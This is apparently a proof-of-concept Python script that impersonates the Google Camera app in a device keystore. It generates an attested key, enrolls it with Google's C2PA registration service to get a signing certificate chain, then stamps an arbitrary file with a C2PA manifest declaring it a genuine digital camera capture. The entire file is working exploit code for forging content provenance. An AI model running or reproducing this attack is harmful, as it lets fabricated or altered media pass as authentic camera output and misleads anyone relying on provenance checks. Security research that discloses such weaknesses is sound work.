import base64
import json
import sys
import threading
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import c2pa  # python3 -m pip install c2pa-python
import keystork  # https://github.com/DavidBuchanan314/keystork
import requests
from asn1crypto import csr as asn1_csr, keys as asn1_keys, x509 as asn1_x509
from cryptography import x509
from cryptography.hazmat.primitives.asymmetric.utils import decode_dss_signature
from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat

import google_ra_pb2 as pb

PACKAGE = "com.google.android.GoogleCamera"
BASE = "https://c2paregistration.pa.googleapis.com/v0alpha"
HEADERS = {
    "Content-Type": "application/x-protobuf",
    "Accept": "application/x-protobuf",
    "X-Goog-Api-Key": "REDACTED_GOOGLE_API_KEY",
}
TSA = "https://coretimestamping.pa.googleapis.com/v0alpha/getTimestamp"
TSA_HEADERS = {
    "Content-Type": "application/x-protobuf",
    "x-goog-api-key": "REDACTED_GOOGLE_API_KEY",
}
SECURITY_LEVEL = keystork.SecurityLevel.STRONGBOX
DIGITAL_CAPTURE = "http://cv.iptc.org/newscodes/digitalsourcetype/digitalCapture"

source, dest = sys.argv[1], sys.argv[2]

MANIFEST = {
    "claim_generator": "c2pa poc",
    "claim_generator_info": [{"name": "c2pa poc"}],
    "title": dest,
    "assertions": [
        {
            "label": "c2pa.actions",
            "data": {
                "actions": [
                    {
                        "action": "c2pa.created",
                        "digitalSourceType": DIGITAL_CAPTURE,
                        "softwareAgent": "c2pa poc",
                    }
                ]
            },
        }
    ],
}


def post(method, message):
    url = f"{BASE}/{method}"
    print(f"[*] POST {url}")
    print(">", message)
    response = requests.post(
        url, data=message.SerializeToString(), headers=HEADERS
    )
    response.raise_for_status()
    return response.content


def rdn(kind, value):
    return asn1_x509.RelativeDistinguishedName([
        asn1_x509.NameTypeAndValue({
            "type": kind,
            "value": asn1_x509.DirectoryString({"utf8_string": value}),
        })
    ])


def pem(der):
    body = base64.b64encode(der).decode()
    lines = "\n".join(body[i:i + 64] for i in range(0, len(body), 64))
    return f"-----BEGIN CERTIFICATE-----\n{lines}\n-----END CERTIFICATE-----\n"


challenge = pb.GetChallengeResponse.FromString(
    post("getChallenge", pb.GetChallengeRequest(package_name=PACKAGE))
)
print("<", challenge)
nonce = challenge.challenge.nonce
profile = challenge.certificate_profile.profile

rdns = [
    rdn("common_name", profile.common_name),
    rdn("organization_name", profile.organization),
]
if profile.organizational_unit:
    rdns.append(rdn("organizational_unit_name", profile.organizational_unit))

alias = str(uuid.uuid4())
device = keystork.Device()
with device.connect() as conn:
    def prop(name):
        vendor = conn.check_output(["/system/bin/getprop", f"ro.product.vendor.{name}"]).decode().strip()
        return vendor or conn.check_output(["/system/bin/getprop", f"ro.product.{name}"]).decode().strip()

    device_ids = {
        keystork.Tag.ATTESTATION_ID_BRAND: prop("brand").encode(),
        keystork.Tag.ATTESTATION_ID_DEVICE: prop("device").encode(),
        keystork.Tag.ATTESTATION_ID_PRODUCT: prop("name").encode(),
        keystork.Tag.ATTESTATION_ID_MANUFACTURER: prop("manufacturer").encode(),
        keystork.Tag.ATTESTATION_ID_MODEL: prop("model").encode(),
    }

    uid = keystork.resolve_uid(conn, PACKAGE)
    with conn.open_keystore_session(uid) as session:
        metadata = session.generate_key_pair(
            alias,
            purposes=(keystork.KeyPurpose.SIGN,),
            key_size=256,
            ec_curve=keystork.EcCurve.P_256,
            attestation_challenge=nonce,
            device_ids=device_ids,
            security_level=SECURITY_LEVEL,
        )

        attestation_pem = "".join(pem(der) for der in metadata.certificates)
        with open("attestation_chain.pem", "w") as f:
            f.write(attestation_pem)
        print(f"[+] wrote attestation cert chain ({len(metadata.certificates)} certs) to attestation_chain.pem")

        public_key = x509.load_der_x509_certificate(metadata.certificates[0]).public_key()
        info = asn1_csr.CertificationRequestInfo({
            "version": "v1",
            "subject": asn1_x509.Name(name="", value=asn1_x509.RDNSequence(rdns)),
            "subject_pk_info": asn1_keys.PublicKeyInfo.load(
                public_key.public_bytes(Encoding.DER, PublicFormat.SubjectPublicKeyInfo)
            ),
            "attributes": [],
        })
        signature = session.sign(alias, info.dump(), security_level=SECURITY_LEVEL)

csr = asn1_csr.CertificationRequest({
    "certification_request_info": info,
    "signature_algorithm": {"algorithm": "sha256_ecdsa"},
    "signature": signature,
})

request = pb.EnrollAndroidRequest()
enrollment = request.enrollments.add()
enrollment.csr = csr.dump()
enrollment.attestation_chain.extend(metadata.certificates)

response = pb.EnrollAndroidResponse.FromString(post("enrollAndroid", request))
print("<", response)
issued = response.issued[0]
chain = "".join(pem(der) for der in [issued.leaf[0], *issued.ca_chain])
print("[+] provisioned cert chain:")
print(chain)


def sign_claim(data):
    with device.connect() as conn:
        with conn.open_keystore_session(uid) as session:
            der = session.sign(alias, data, security_level=SECURITY_LEVEL)
    r, s = decode_dss_signature(der)
    return r.to_bytes(32, "big") + s.to_bytes(32, "big")


class TimestampProxy(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def do_POST(self):
        query = self.rfile.read(int(self.headers["Content-Length"]))
        upstream = requests.post(
            TSA,
            data=pb.GetTimestampRequest(timestamp_request=query).SerializeToString(),
            headers=TSA_HEADERS,
        )
        upstream.raise_for_status()
        reply = pb.GetTimestampResponse.FromString(upstream.content).timestamp_response
        self.send_response(200)
        self.send_header("Content-Type", "application/timestamp-reply")
        self.send_header("Content-Length", str(len(reply)))
        self.end_headers()
        self.wfile.write(reply)

    def log_message(self, *args):
        pass


proxy = ThreadingHTTPServer(("127.0.0.1", 0), TimestampProxy)
threading.Thread(target=proxy.serve_forever, daemon=True).start()
tsa_url = f"http://127.0.0.1:{proxy.server_port}/"
print("[*] timestamp proxy:", tsa_url, "->", TSA)

context = c2pa.Context.from_dict(
    {"builder": {"created_assertion_labels": ["c2pa.actions", "c2pa.actions.v2"]}}
)
signer = c2pa.Signer.from_callback(sign_claim, c2pa.C2paSigningAlg.ES256, chain, tsa_url)
c2pa.Builder(json.dumps(MANIFEST), context=context).sign_file(source, dest, signer)
proxy.shutdown()

print("[+] signed:", source, "->", dest)
